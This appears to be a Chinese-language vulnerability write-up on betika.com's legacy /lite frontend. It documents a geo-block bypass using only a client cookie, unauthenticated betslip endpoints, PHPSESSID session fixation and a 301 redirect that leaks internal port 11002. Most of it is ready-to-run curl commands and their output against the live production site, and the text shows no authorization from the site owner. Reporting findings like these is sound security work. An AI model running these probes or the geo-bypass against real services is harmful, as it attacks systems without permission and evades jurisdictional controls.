# Betika /lite 遗留前端：地域门禁 cookie 绕过 + 会话固定 + 尾斜杠 301 泄露内部端口

## 1. 地域门禁只靠客户端 cookie
默认出口（实测厄瓜多尔）访问 /lite/en-ke/login 得到 6443B 的
`We currently do not have operations in …` 封锁页。加 cookie 即拿到真实页面：

```
curl -sk -b 'btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1' \
  'https://www.betika.com/lite/en-ke/login?ck=1'
# → 200 202273B，含 <form action="https://www.betika.com/lite/en-ke/login/authenticate" method="post">
#   input name=mobile / password / remember / ref，无 CSRF token
```

X-Forwarded-For / X-Real-IP / CF-Connecting-IP 等 IP 头无效，只有该 cookie 生效。

## 2. betslip 全族未鉴权 + 会话固定
betslip.min.js 暴露的接口：/betslip/add|remove|clearslip|updatestake、
/virtualbetslip/add、/jackpots/add、/jackpots/autopick?id=、/notifications/markasread?page=、
/offers/freejackpot/add、/sababisha/add、/winboost/add。全部无需登录、无 CSRF token。

```
curl -sk -X POST https://www.betika.com/lite/en-ke/betslip/add \
  -H 'Cookie: PHPSESSID=EEEEEEEEEEEEEEEEEEEEEEEEEE' \
  -d 'match_id=910001&sub_type_id=1&pos=1'
# → 201 application/json，无 Set-Cookie: PHPSESSID（客户端指定 ID 被原样接受）
```

- 会话状态跨 ke-frontendui-1..11 实例共享（响应头 x-host 泄露实例名）。
- 会话 ID 含 `../` 也被接受（无 strict mode / 不轮换）→ 会话固定（CWE-384）前提成立。
- PHPSESSID 的 Set-Cookie 无 HttpOnly / Secure / SameSite。
- `?PHPSESSID=` 查询参数不被接受。

## 3. 尾斜杠 301 → 绝对 URL 泄露内部监听端口 11002（info-expose）

### 前置
- 零鉴权、零 Cookie；能访问 https://www.betika.com（Cloudflare 前置，带正常浏览器 UA）。
- 目标为遗留 PHP 前端，locale 路径族形如 /lite/{locale}，反代后面是多台 {cc}-frontendui-N 实例。

### 请求（一发定性）
```
curl -sk -D - -o /dev/null 'https://www.betika.com/lite/en-ke'
```
实测回显：
```
HTTP/2 301
location: http://www.betika.com:11002/en-ke/
x-host: ke-frontendui-9
```
- 注意：必须**不带**尾斜杠。带尾斜杠的 /lite/en-ke/ 直接 200，不触发跳转。

### 判据
- 301/302 且 Location 是**绝对 URL**，其中带非标端口（本例 11002）与非 443 的明文 scheme（http）。
- 响应头 x-host 直接给出后端实例名（ke-frontendui-9 / cd-frontendui-2 …），进一步确认这是实例内拼接。
- 多 locale 交叉验证口径一致：
```
for l in en-ke fr-cd en-gh en-ug; do
  curl -sk -D - -o /dev/null "https://www.betika.com/lite/$l" | grep -Ei '^(HTTP|location|x-host)'
done
# en-ke / en-gh / en-ug → location: http://www.betika.com:11002/<locale>/
# fr-cd → location: http://www.betika.com:11002/fr-cd/   (x-host: cd-frontendui-2)
```

### 证明不是边缘/代理驱动（不可被 X-Forwarded-* 纠正）
```
curl -sk -D - -o /dev/null \
  -H 'X-Forwarded-Proto: https' \
  -H 'X-Forwarded-Host: evil.example' \
  'https://www.betika.com/lite/en-ke'
# → 仍为 301，location 原样 http://www.betika.com:11002/en-ke/
```
说明 Location 由应用内部配置（内部监听地址 + http scheme）自行拼绝对 URL，不读取反代头。
这同时说明它不是一个可用开放重定向——目标被钉死在本域 + 内部端口。

### 影响与边界
- 泄露：后端 PHP 前端内部监听端口 11002、明文 http scheme、实例命名规则（*-frontendui-N）。
- 可用性副作用：该 301 在公网边缘不可用——代理侧不放行 11002，跟随后得到本地 502（remote_ip=127.0.0.1），即真实用户被带到不可达地址（轻度拒绝服务/体验损坏）。
- 定性：low / info-expose。11002 本身不要指望直连，它只在反代内部可达。
- 常见失败原因（排查顺序）：① 加了尾斜杠 → 不触发；② 用了小写/错误 locale 前缀 → 走 WAF 403 或 404，别误判为无漏洞；③ 本机有系统代理且代理重写响应 → Location 被改写，必须 --noproxy '*' 复核一次；④ 不带浏览器 UA 吃 Cloudflare 质询页。

## 4. finding#196 会话固定补充取证与影响上限

同任务第二次独立取证（finding_id=196），复核会话固定链路：

```
# a) 指定任意 26 字符 ID，观察是否被原样接受且不重签
curl -sk -D - -X POST https://www.betika.com/lite/en-ke/betslip/add \
  -H 'Cookie: PHPSESSID=EEEEEEEEEEEEEEEEEEEEEEEEEE' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'match_id=910001&sub_type_id=1&pos=1'
# → HTTP 201, application/json, x-host: ke-frontendui-5；无 Set-Cookie: PHPSESSID

# b) 同 ID 再压一条，看会话态是否累加（证明状态绑定在该可控 ID 上）
curl -sk -D - -X POST https://www.betika.com/lite/en-ke/betslip/add \
  -H 'Cookie: PHPSESSID=EEEEEEEEEEEEEEEEEEEEEEEEEE' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'match_id=920001&sub_type_id=1&pos=1'
# → 201，betslip 键 = ["910001","920001","930001"...]，跨
#   ke-frontendui-3/5/6/9/10/11 实例一致

# c) 特殊字符也照收（无 strict mode）
#   PHPSESSID=../../../../tmp/xx 两次请求状态互通

# d) 对照：查询参数入口不存在
GET /lite/en-ke/?PHPSESSID=...  → 服务器另行下发新 ID，参数被忽略
```

### 判据
同时满足以下四条即判定会话固定技术前提成立：
1. 客户端指定 PHPSESSID 后响应**不含** `Set-Cookie: PHPSESSID=`（不重新生成）；
2. 连续请求的状态（betslip 键）绑定在该 ID 上并累加；
3. 响应头 x-host 显示请求分散在不同 frontendui 实例而会话不变 → 状态存共享存储；
4. Set-Cookie 只给 `expires/max-age/path`，缺 HttpOnly/Secure/SameSite。

### 影响上限（重要，勿夸大）
- 已验证：会话固定机制成立（CWE-384 技术前提齐备），攻击者可用自己设定的 ID 让对方“建会话”。
- 未验证：登录成功后 PHPSESSID 是否轮换——地域门禁挡住真实账号登录流程（封锁页 6443B），因此本条**不宣称账号接管**。
- 要升级为接管，需另有一条能向受害者浏览器植入该域 cookie 的通道（同域子域 XSS、cookie 注入），否则只是机制层面的适用性发现。

## 注意
- betslip 接口只改会话态，不产生真实下注/资金动作；不要调 deposit/withdraw。
- 平台代理不放行 11002 端口（返回本地 502 remote_ip=127.0.0.1），不是源站回显。